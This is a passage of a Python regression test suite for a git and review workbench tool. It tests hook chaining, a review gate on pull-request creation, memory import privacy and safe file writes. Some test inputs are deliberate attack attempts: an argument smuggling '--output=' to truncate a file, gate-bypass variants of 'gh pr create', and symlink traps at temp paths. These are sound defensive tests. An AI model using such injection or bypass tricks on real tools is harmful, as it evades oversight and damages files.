--title --head other-branch"}}));assert "deny" in rg_long.stdout;h_helper_d=repo/".git/hooks"/"_";h_helper_d.mkdir(parents=True,exist_ok=True);bname_log=tp/"hook-bname.txt";_stub(h_helper_d/"helper.sh",f"#!/bin/sh\nrecord_bname() {{ printf '%s' \"$1\" > {str(bname_log)!r}; }}\n");_stub(repo/".git/hooks"/"pre-push","#!/bin/sh\n. \"$(dirname -- \"$0\")/_/helper.sh\"\nrecord_bname \"$(basename \"$0\")\"\n[ \"$(basename \"$0\")\" = \"pre-push\" ]\n",);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);assert bname_log.read_text()=="pre-push";s_ki=tp/"s13-ki";s_ki.mkdir();(s_ki/"n.txt").write_text("N\n");d_ki=tp/"vault/Plans"/"d13-ki";d_ki.mkdir(parents=True);(d_ki/"ki_old.txt").write_text("KI_PRECIOUS\n");orig_ex13=arch_mod._linux_rename_exchange;ki_stage=[None]
 def _ex_then_sigint(pa,*a,**kw):
  ok,err=orig_ex13(pa,*a,**kw)
  if ok:ki_stage[0]=Path(pa);raise KeyboardInterrupt("simulated SIGINT right after renameat2")
  return ok,err
 old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"]=str(tp/"vault");os.environ["HOME"]=str(tp);os.environ["FACTORIO_WB_STATE"]=str(tp/"state13-ki");arch_mod._linux_rename_exchange=_ex_then_sigint;saw_ki=False
 try:arch_mod.main([str(s_ki),str(d_ki),"--overwrite"])
 except KeyboardInterrupt:saw_ki=True
 finally:
  arch_mod._linux_rename_exchange=orig_ex13
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert saw_ki and ki_stage[0]is not None and(ki_stage[0]/"ki_old.txt").read_text()=="KI_PRECIOUS\n";perm_mem=tp/"perm-mem";perm_mem.mkdir();os.chmod(perm_mem,0o755);(perm_mem/"feedback_p.md").write_text("---\nname: 'Vulkan ICD Rule'\ndescription: 'Check Vulkan ICD'\ntype: feedback\nscope: global\ntriggers: 'vulkan'\n---\nAlways check vulkan icd.\n");perm_st=tp/"perm-state";perm_st.mkdir();os.chmod(perm_st,0o755);old_um=os.umask(0)
 try:out_mi=mi_mod.decide({"event":"prompt","session_id":"sp13","cwd":str(repo),"prompt":"check vulkan icd"},{"vault_dir":str(tp/"vault"),"memory_dir":str(perm_mem),"name":"T"},str(perm_st),_dt.datetime.now())
 finally:os.umask(old_um)
 assert out_mi is not None;assert(perm_st.lstat().st_mode&0o077)==0;assert((perm_st/"fts-cache.sqlite").lstat().st_mode&0o077)==0;r_qst=_run_t([wbs_bin],env);assert "no active cached cooldowns" in r_qst.stdout and "all pools ready" not in r_qst.stdout
def test_r14_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");mem_bin=_lbin(tp,"wb-memory");cr_mod=_load_script("cr_r14",REPO/"bin"/"cross-review");wbs_mod=_load_script("wbs_r14",REPO/"bin"/"wb-status");arch_mod=_load_script("arch_r14",REPO/"bin"/"wb-archive-lab");bare=tp/"b14.git";repo=tp/"code"/"game";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".gitattributes").write_text(".gitattributes -diff\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/".gitattributes").write_text(".gitattributes -diff\n*.lua -diff\n");_gac(repo,env,"attr update",".");_lbl14,dbody14=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "+*.lua -diff" in dbody14;husky_sub=repo/".husky"/"_";husky_sub.mkdir(parents=True);_stub(repo/".husky"/"pre-push","#!/bin/sh\necho 'HUSKY_PARENT_REJECT' >&2\nexit 1\n");_stub(husky_sub/"pre-push",'#!/bin/sh\nexec "$(dirname -- "$0")/../pre-push" "$@"\n');_g(real_git,repo,env,"config","--local","core.hooksPath",str(husky_sub));assert _rc0([pp_bin,"install","--repo",str(repo)],env);(repo/".gitignore").write_text(".husky/\n");_gac(repo,env,"ignore local husky dir",".gitignore");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_hpush=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_hpush.returncode!=0 and "HUSKY_PARENT_REJECT" in r_hpush.stderr;outside_collide=tp/"code-game";outside_collide.mkdir();c_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));assert c_slug==_re.sub(r"[^A-Za-z0-9]","-",str(outside_collide.resolve()));c_mem=tp/".claude/projects"/c_slug/"memory";c_mem.mkdir(parents=True);(c_mem/"private_outside.md").write_text("---\nname: Outside\ntype: user\n---\nOUTSIDE_CODE_GAME_SECRET\n");r_imp=_run_t([mem_bin,"import","--apply"],env);assert r_imp.returncode==0 and "ambiguous" in r_imp.stderr.lower();mem_store=tp/".local/share/factorio-workbench/memory";all_m14="\n".join(p.read_text()for p in mem_store.glob("*.md"))if mem_store.is_dir()else "";assert "OUTSIDE_CODE_GAME_SECRET" not in all_m14;r_imp_map=_run_t([mem_bin,"import","--apply","--map",f"{c_slug}={repo}"],env);assert r_imp_map.returncode==0;all_m14_mapped="\n".join(p.read_text()for p in mem_store.glob("*.md"));assert "OUTSIDE_CODE_GAME_SECRET" in all_m14_mapped;gh_home=tp/"gh-switch-home";gh_d1=gh_home/"hooks-v1";gh_d2=gh_home/"hooks-v2";gh_d1.mkdir(parents=True);gh_d2.mkdir(parents=True);_stub(gh_d1/"pre-push","#!/bin/sh\necho 'USER_HOOK_V1'\n");_stub(gh_d2/"pre-push","#!/bin/sh\necho 'USER_HOOK_V2'\n");gh_env=dict(_env(gh_home),CODEX_HOME=str(gh_home/".codex"));_run_ok([real_git,"config","--file",str(gh_home/".gitconfig"),"core.hooksPath",str(gh_d1)],gh_env)
 assert _rc0([str(REPO/"install.sh")],gh_env);_run_ok([real_git,"config","--file",str(gh_home/".gitconfig"),"core.hooksPath",str(gh_d2)],gh_env);assert _rc0([str(REPO/"install.sh")],gh_env);assert _rc0([str(REPO/"install.sh"),"uninstall"],gh_env);assert "USER_HOOK_V1" in(gh_d1/"pre-push").read_text()and not(gh_d1/"pre-push.wb-chained").exists();assert "USER_HOOK_V2" in(gh_d2/"pre-push").read_text()and not(gh_d2/"pre-push.wb-chained").exists();fsynced_dirs=[];orig_fdir=arch_mod.wbconf.fsync_dir
 def _rec_fdir(dp,strict=False):fsynced_dirs.append((str(dp),bool(strict)));return orig_fdir(dp,strict=strict)
 s14=tp/"s14-nested";(s14/"sub"/"deep").mkdir(parents=True);(s14/"sub"/"deep"/"f.txt").write_text("hi\n");d14=tp/"vault/Plans"/"d14-nested";old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(tp/"st14");arch_mod.wbconf.fsync_dir=_rec_fdir
 try:assert arch_mod.main([str(s14),str(d14)])==0
 finally:
  arch_mod.wbconf.fsync_dir=orig_fdir
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert any(p.endswith("/sub/deep")and st for p,st in fsynced_dirs);fh_p=repo/".git"/"FETCH_HEAD"
 if fh_p.exists():fh_p.unlink()
 assert wbs_mod._fetch_age_label(str((repo/".git").resolve()),1_700_000_000.0)=="fetch age unknown"
def test_r15_reg(tmp_path:Path):
 tp=tmp_path;import hashlib as _hl;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");mem_bin=_lbin(tp,"wb-memory");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");cr_mod=_load_script("cr_r15",REPO/"bin"/"cross-review");arch_mod=_load_script("arch_r15",REPO/"bin"/"wb-archive-lab");wbrun_mod=_load_script("wbrun_r15",REPO/"bin"/"wb-run");wbs_mod=_load_script("wbs_r15",REPO/"bin"/"wb-status");sub_repo=tp/"submod-r15";_run_ok([real_git,"init","-q","-b","main",str(sub_repo)],env);_g(real_git,sub_repo,env,"config","user.email","t@e.c");_g(real_git,sub_repo,env,"config","user.name","T");(sub_repo/"sub.txt").write_text("v1\n");_gac(sub_repo,env,"sub v1",".");sub_oid1=_run_ok([real_git,"-C",str(sub_repo),"rev-parse","HEAD"],env,capture_output=True,text=True).stdout.strip();(sub_repo/"sub.txt").write_text("v2\n");_g(real_git,sub_repo,env,"commit","-am","sub v2","-q");sub_oid2=_run_ok([real_git,"-C",str(sub_repo),"rev-parse","HEAD"],env,capture_output=True,text=True).stdout.strip();bare=tp/"b15.git";repo=tp/"code"/"p15";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_g(real_git,repo,env,"config","user.email","t@e.c");_g(real_git,repo,env,"config","user.name","T");_g(real_git,repo,env,"config","diff.ignoreSubmodules","all");_g(real_git,repo,env,"remote","add","origin",str(bare));(repo/"vendor"/"sub").mkdir(parents=True);(repo/"lib.rs").write_text("pub fn x() -> i32 { 1 }\n");_g(real_git,repo,env,"add","lib.rs");_g(real_git,repo,env,"update-index","--add","--cacheinfo",f"160000,{sub_oid1},vendor/sub");_g(real_git,repo,env,"commit","-q","-m","commit A");_push_seed(repo,env,"main");payload_b=b"RELEASE_BINARY_V1\n";(repo/"app.bin").write_bytes(payload_b);(repo/"SHA256SUMS").write_text(f"{_hl.sha256(payload_b).hexdigest()}  app.bin\n");(repo/"SHA256SUMS.asc").write_text("-----BEGIN PGP SIGNATURE-----\niQIzBAABCAAdFiEE...\n-----END PGP SIGNATURE-----\n");(repo/"SHA256SUMS.sig").write_bytes(b"\x00\x01DETACHED_SIG_BYTES\xff");(repo/"lib.rs").write_text("pub fn x() -> i32 { 2 }\n");_g(real_git,repo,env,"add","app.bin","SHA256SUMS","SHA256SUMS.asc","SHA256SUMS.sig","lib.rs");_g(real_git,repo,env,"update-index","--add","--cacheinfo",f"160000,{sub_oid2},vendor/sub");_g(real_git,repo,env,"commit","-q","-m","commit B");_lbl15,dbody15=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert sub_oid2[:12]in dbody15 and "+pub fn x() -> i32 { 2 }" in dbody15;_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);commit_a=_run_ok([real_git,"-C",str(repo),"rev-parse","HEAD~1"],env,capture_output=True,text=True).stdout.strip()
 _g(real_git,repo,env,"checkout","-q","-b","feat-rewind");(repo/"lib.rs").write_text("pub fn x() -> i32 { 3 }\n");_g(real_git,repo,env,"commit","-am","commit C","-q");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert _run_t([rg_sh],env,input=json.dumps({"session_id":"s15","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title ok"}})).stdout=="";_run_ok([real_git,"--git-dir",str(bare),"update-ref","refs/heads/main",commit_a],env);rg_rew=_run_t([rg_sh],env,input=json.dumps({"session_id":"s15","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title rewound"}}));assert "deny" in rg_rew.stdout;s15=tp/"s15";s15.mkdir();(s15/"new.txt").write_text("NEW\n");d15=tp/"vault/Plans"/"d15";d15.mkdir(parents=True);(d15/"orig.txt").write_text("V1\n");old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(tp/"st15")
 try:rc_inp=arch_mod.main([str(s15),str(d15),"--overwrite"],_before_publish_hook=lambda:(d15/"added_concurrently.txt").write_text("DO_NOT_LOSE\n"),)
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert rc_inp==2;saved_conc=list((tp/"st15").rglob("added_concurrently.txt"))+list((tp/"vault").rglob("added_concurrently.txt"));assert any(p.read_text()=="DO_NOT_LOSE\n" for p in saved_conc);dang_hd=tp/"dangling-hooks";dang_hd.mkdir();(dang_hd/"pre-push").symlink_to("/nonexistent/user/hook-target");_wbv.install_pre_push_hook_at(dang_hd,pp_bin);assert os.path.islink(dang_hd/"pre-push.wb-chained");(dang_hd/"pre-push").unlink();(dang_hd/"pre-push").symlink_to("/nonexistent/user/hook-target-v2");_wbv.install_pre_push_hook_at(dang_hd,pp_bin);assert os.readlink(dang_hd/"pre-push.wb-chained")=="/nonexistent/user/hook-target";assert os.readlink(dang_hd/"pre-push.wb-chained.2")=="/nonexistent/user/hook-target-v2";_wbv.uninstall_pre_push_hook_at(dang_hd);assert os.path.islink(dang_hd/"pre-push")and os.readlink(dang_hd/"pre-push")=="/nonexistent/user/hook-target-v2";rg_base=tp/"rgsub";rg_code=rg_base/"code";rg_collide=tp/"rgsub-code";rg_code.mkdir(parents=True);rg_collide.mkdir(parents=True);root_slug=_re.sub(r"[^A-Za-z0-9]","-",str(rg_code.resolve()));assert root_slug==_re.sub(r"[^A-Za-z0-9]","-",str(rg_collide.resolve()));rg_cmem=tp/"claude-rg"/root_slug/"memory";rg_cmem.mkdir(parents=True);(rg_cmem/"leak_global.md").write_text("---\nname: G\ntype: user\n---\nCOLLIDING_ROOT_GLOBAL_SECRET\n");r_rg_imp=_run_t([mem_bin,"import","--apply","--include-legacy-root-global","--claude-dir",str(tp/"claude-rg"),"--code-dir",str(rg_code)],env);assert r_rg_imp.returncode==0 and "ambiguous" in r_rg_imp.stderr.lower();mem_store=tp/".local/share/factorio-workbench/memory";all_m15="\n".join(p.read_text()for p in mem_store.glob("*.md"))if mem_store.is_dir()else "";assert "COLLIDING_ROOT_GLOBAL_SECRET" not in all_m15;contradict_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA"}','{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"llvmpipe"}',]);assert len(contradict_recs)==2;ok_adp,_=wbrun_mod.verify_adapter_records("bevy-vulkan",contradict_recs);assert not ok_adp;v_repo=tp/"exp-vault";(v_repo/"Log").mkdir(parents=True);(v_repo/"Projects").mkdir(parents=True);_run_ok([real_git,"init","-q","-b","main",str(v_repo)],env);_setup_repo_cfg(v_repo,bare,env);_g(real_git,v_repo,env,"commit","--allow-empty","-q","-m","v");orig_ccr=wbs_mod._collect_common_refs;exp_dl=wbs_mod._Deadline(wbs_mod.time.perf_counter(),5000.0,deep=False)
 def _expire_after_refs(*a,**kw):res=orig_ccr(*a,**kw);exp_dl.deadline=0.0;return res
 wbs_mod._collect_common_refs=_expire_after_refs
 try:v_lines=wbs_mod.section_vault({"vault_dir":str(v_repo),"voice_profile":str(v_repo/"vp.md"),"recall_skip_pages":[]},{"vault-backup.timer":"inactive"},exp_dl)
 finally:wbs_mod._collect_common_refs=orig_ccr
 v_git_ln=next((ln for ln in v_lines if "git" in ln),"");assert "[deferred: use --deep]" in v_git_ln and "no upstream" not in v_git_ln
def test_r16_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv;env=_ec(tp);_a=REAL_GIT;_inst_ok(env);_s=_lbin(tp,"cross-review");_t=_lbin(tp,"wb-git-pre-push");_q=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");_u=_load_script("cr_r16",REPO/"bin"/"cross-review");_n=_load_script("arch_r16",REPO/"bin"/"wb-archive-lab");_j=_load_script("wbrun_r16",REPO/"bin"/"wb-run");_h=_load_script("inst_r16",REPO/"install.py");s16=tp/"s16";s16.mkdir();(s16/"new.txt").write_text("NEW\n");d16=tp/"vault/Plans"/"d16";d16.mkdir(parents=True);(d16/"existing.txt").write_text("ORIG_V1\n");_o,_r,_p=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(tp/"st16")
 try:_k=_n.main([str(s16),str(d16),"--overwrite"],_after_scan_hook=lambda:(d16/"existing.txt").write_text("EDITED_DURING_SCAN\n"),)
 finally:
  if _o is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=_o
  if _r is not None:os.environ["HOME"]=_r
  if _p is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=_p
 assert _k==2 and(d16/"existing.txt").read_text()=="EDITED_DURING_SCAN\n";_d=tp/"gap-hooks";_d.mkdir();_stub(_d/"pre-push.wb-chained.2","#!/bin/sh\necho OLD_ALLOW\nexit 0\n");_stub(_d/"pre-push","#!/bin/sh\necho NEW_REJECT >&2\nexit 1\n");_wbv.install_pre_push_hook_at(_d,_t);assert(_d/"pre-push.wb-chained.3").is_file()and not(_d/"pre-push.wb-chained").exists();_i=_wbv.discover_chained_pre_push_hooks(str(tp),invoked_hook=str(_d/"pre-push"));assert _i and _i[-1].name=="pre-push.wb-chained.3";_v=tp/"b16.git";_b=tp/"code"/"p16";_b.parent.mkdir(parents=True,exist_ok=True);_init_bare(_v,env);_run_ok([_a,"init","-q","-b","main",str(_b)],env);_setup_repo_cfg(_b,_v,env);(_b/".gitattributes").write_text("build -diff\n");_stub(_b/"build","#!/bin/sh\necho v1\n");_gac(_b,env,"init",".");_push_seed(_b,env,"main");_g(_a,_b,env,"checkout","-q","-b","develop");(_b/"dev_only.rs").write_text("pub fn dev() {}\n");_gac(_b,env,"dev advance","dev_only.rs");_push_seed(_b,env,"develop");_g(_a,_b,env,"checkout","-q","main");(_b/"main_a2.rs").write_text("pub fn a2() {}\n");_gac(_b,env,"main A2","main_a2.rs");_g(_a,str(_b),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(_a,_b,env,"remote","set-head","origin","main");_g(_a,_b,env,"checkout","-q","-b","feat16","origin/main");_stub(_b/"build","#!/bin/sh\necho SECRET_BUILD_STEP_V2\n");_gac(_b,env,"update build script","build");ab,_y=_u.read_diff(str(_b),"origin/main...HEAD");assert "+echo SECRET_BUILD_STEP_V2" in _y;_stub_cdx_ok(tp);assert _rc0([_s,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_b),"--diff","origin/main...HEAD"],env);assert _run_t([_q],env,input=json.dumps({"session_id":"s16","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":"gh pr create --title ok"}})).stdout=="";_run_ok([_a,"--git-dir",str(_v),"symbolic-ref","HEAD","refs/heads/develop"],env);_w=_run_t([_q],env,input=json.dumps({"session_id":"s16","cwd":str(_b),"tool_name":"Bash","tool_input":{"command":"gh pr create --title stale-default"}}));assert "deny" in _w.stdout;_m=_j.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.1"}','{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.2"}','{"event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","driver":"llvmpipe","driver_info":"Mesa"}',]);_z,aa=_j.verify_adapter_records("bevy-vulkan",_m);assert not _z;_f=tp/"priv-cfg-dir";_f.mkdir();_c=_f/"AGENTS.md";_c.write_text("# Private Header\n");os.chmod(_c,0o600);_e=tp/"symlink-victim.txt";_e.write_text("UNTOUCHED\n")
 (_f/f".AGENTS.md.{os.getpid()}.tmp").symlink_to(_e);(_f/f".AGENTS.md.rollback-{os.getpid()}.tmp").symlink_to(_e);_x=os.umask(0o022)
 try:_l=_h._snapshot_single_path(_c);_h._upsert_block(_c,"workbench rule",dry=False);assert(_c.lstat().st_mode&0o777)==0o600;_h._restore_single_path(_c,_l);assert(_c.lstat().st_mode&0o777)==0o600
 finally:os.umask(_x)
 assert _e.read_text()=="UNTOUCHED\n"
def test_r17_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbvault as _wbvault;import wbverify as _wbv;env=_ec(tp);_b=REAL_GIT;_inst_ok(env);_j=_lbin(tp,"cross-review");_e=_lbin(tp,"wb-git-pre-push");_k=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");_s=str(tp/".local/share/factorio-workbench/hooks"/"memory-inject.py");_p=_load_script("cr_r17",REPO/"bin"/"cross-review");_i=_load_script("wbrun_r17",REPO/"bin"/"wb-run");_t=tp/"b17.git";_a=tp/"code"/"p17";_a.parent.mkdir(parents=True,exist_ok=True);_init_bare(_t,env);_run_ok([_b,"init","-q","-b","main",str(_a)],env);_setup_repo_cfg(_a,_t,env);_stub(_a/"build.so","#!/bin/sh\necho v1\n");_gac(_a,env,"init",".");_push_seed(_a,env,"main");_stub(_a/"build.so","#!/bin/sh\necho EXECUTABLE_SO_SCRIPT_DELTA\n");_gac(_a,env,"update build.so","build.so");_y,_w=_p.read_diff(str(_a),"origin/main...HEAD");assert "+echo EXECUTABLE_SO_SCRIPT_DELTA" in _w;_d="#!/bin/sh\necho 'USER_PERM_GATE_REJECT' >&2\nexit 1\n";(_a/".git/hooks"/"pre-push").write_text(_d);os.chmod(_a/".git/hooks"/"pre-push",0o644);assert _rc0([_e,"install","--repo",str(_a),"--preserve-local-hooks"],env);(_a/".git/hooks"/"pre-push").write_text(_d);os.chmod(_a/".git/hooks"/"pre-push",0o755);assert _rc0([_e,"install","--repo",str(_a),"--preserve-local-hooks"],env);_stub_cdx_ok(tp);assert _rc0([_j,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_a),"--diff","origin/main...HEAD"],env);_l=_run_t([_b,"-C",str(_a),"push","origin","main"],env);assert _l.returncode!=0 and "USER_PERM_GATE_REJECT" in _l.stderr;(_a/".git/hooks"/"pre-push").write_text(_d);os.chmod(_a/".git/hooks"/"pre-push",0o644);assert _rc0([_e,"install","--repo",str(_a),"--preserve-local-hooks"],env);assert _rc0([_b,"-C",str(_a),"push","origin","main"],env);assert _rc0([_e,"uninstall","--repo",str(_a)],env);assert((_a/".git/hooks"/"pre-push").lstat().st_mode&0o111)==0;_x=_run_t([_k],env,input=json.dumps({"session_id":"s17","cwd":str(_a),"tool_name":"Bash","tool_input":{"command":"'g'h pr create --title t"}}));assert "deny" in _x.stdout;_g(_b,str(_a),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","HEAD:refs/heads/origin/main");(_a/"m2.rs").write_text("pub fn b() {}\n");_gac(_a,env,"main B","m2.rs");_g(_b,str(_a),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(_b,_a,env,"fetch","-q","origin");_g(_b,_a,env,"checkout","-q","-b","feat-lit","origin/main");(_a/"m3.rs").write_text("pub fn c() {}\n");_gac(_a,env,"feat C","m3.rs");assert _rc0([_j,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_a),"--diff","refs/remotes/origin/main...HEAD"],env)
 assert _run_t([_k],env,input=json.dumps({"session_id":"s17","cwd":str(_a),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title ok"}})).stdout=="";_q=_run_t([_k],env,input=json.dumps({"session_id":"s17","cwd":str(_a),"tool_name":"Bash","tool_input":{"command":"gh pr create --base origin/main --title wrong-base"}}));assert "deny" in _q.stdout;_f=tp/"vic17.txt";_f.write_text("SAFE\n");v_f=tp/"v-dir"/"Page.md";v_f.parent.mkdir();(v_f.parent/f".Page.md.{os.getpid()}.tmp").symlink_to(_f);_wbvault._write_fsync_replace(v_f,b"hello\n");_m=tp/"hd17";_m.mkdir();(_m/f".pre-push.{os.getpid()}.tmp").symlink_to(_f);_wbv.install_pre_push_hook_at(_m,_e);assert _f.read_text()=="SAFE\n" and(_f.lstat().st_mode&0o111)==0;_o=tp/"code"/"p17-two";_run_ok([_b,"init","-q","-b","main",str(_o)],env);_h=tp/"ov-mem17";_h.mkdir();(_h/"untagged_priv.md").write_text("---\nname: 'Priv'\ndescription: 'D'\ntype: feedback\ntriggers: 'cargo'\n---\nUNTAGGED_PRIVATE_LEAK\n")
 for r_cwd in(_a,_o):_u=_run_t([_s],dict(env,FACTORIO_WB_MEMORY_DIR=str(_h)),input=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":f"m-{r_cwd.name}","cwd":str(r_cwd),"prompt":"run cargo test build"}));assert "UNTAGGED_PRIVATE_LEAK" not in _u.stdout
 _r=tp/"orca-fail-home";_c=_r/".agents/skills"/"orca-cli"/"SKILL.md";_c.parent.mkdir(parents=True);_c.write_text("ORIG_USER_ORCA_SKILL\n");obin_d=tp/"obin17";obin_d.mkdir();_stub(obin_d/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    p = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli' / 'SKILL.md'","    p.parent.mkdir(parents=True, exist_ok=True)","    p.write_text('PARTIAL_BROKEN_ORCA_WRITE\\n', encoding='utf-8')","    sys.exit(1)","sys.exit(0)","",]),);_n=dict(_env(_r),CODEX_HOME=str(_r/".codex"),PATH=f"{obin_d}:{env['PATH']}");assert _rc0([str(REPO/"install.sh")],_n);assert _run_c([str(REPO/"install.sh"),"check"],dict(_n,WB_SIMULATE_CHECK_FAIL="1")).returncode!=0;assert _c.read_text()=="ORIG_USER_ORCA_SKILL\n";_v,_=_i.verify_adapter_records("bevy-vulkan",[{"name":"GenericAdapter","device_type":"DiscreteGpu","backend":"Vulkan","driver":"Mesa","driver_info":"Mesa 24.2.0 (llvmpipe, LLVM 18)",}]);assert not _v
def test_r18_reg(tmp_path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc_clean;env=_ec(tp);_a=REAL_GIT;_inst_ok(env);_o=_lbin(tp,'cross-review');_l=_lbin(tp,'wb-git-pre-push');ag=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');ab=_load_script('cr_r18',REPO/'bin'/'cross-review');_p=_load_script('arch_r18',REPO/'bin'/'wb-archive-lab');_e=_load_script('wbs_r18',REPO/'bin'/'wb-status');ah=tp/'b18.git';_d=tp/'code'/'p18';_d.parent.mkdir(parents=True,exist_ok=True);_init_bare(ah,env);_run_ok([_a,'init','-q','-b','main',str(_d)],env);_setup_repo_cfg(_d,ah,env);(_d/'.gitattributes').write_text('*.sig -diff\n');_stub(_d/'verify.sig','#!/bin/sh\necho v1\n');_gac(_d,env,'init','.');_push_seed(_d,env,'main')
 for _q in('gh 2>>errors.log pr create --title t','gh pr 2>&1 create --title t','gh <&0 pr create --title t'):ai=_run_t([ag],env,input=json.dumps({'session_id':'s18','cwd':str(_d),'tool_name':'Bash','tool_input':{'command':_q}}));assert 'deny' in ai.stdout
 victim_out=tp/'do-not-truncate.txt';victim_out.write_text('KEEP_INTACT\n');aj=_run_t([_o,'--kind','code','--goal','g','--repo',str(_d),f'--diff=--output={victim_out}','--dry-run'],env);assert aj.returncode!=0 and victim_out.read_text()=='KEEP_INTACT\n';_stub(_d/'verify.sig','#!/bin/sh\necho EXEC_SIG_SCRIPT_V2\n');_gac(_d,env,'update verify.sig','verify.sig');ap,ao=ab.read_diff(str(_d),'origin/main...HEAD');assert '+echo EXEC_SIG_SCRIPT_V2' in ao
 if hasattr(os,'geteuid')and os.geteuid()!=0:
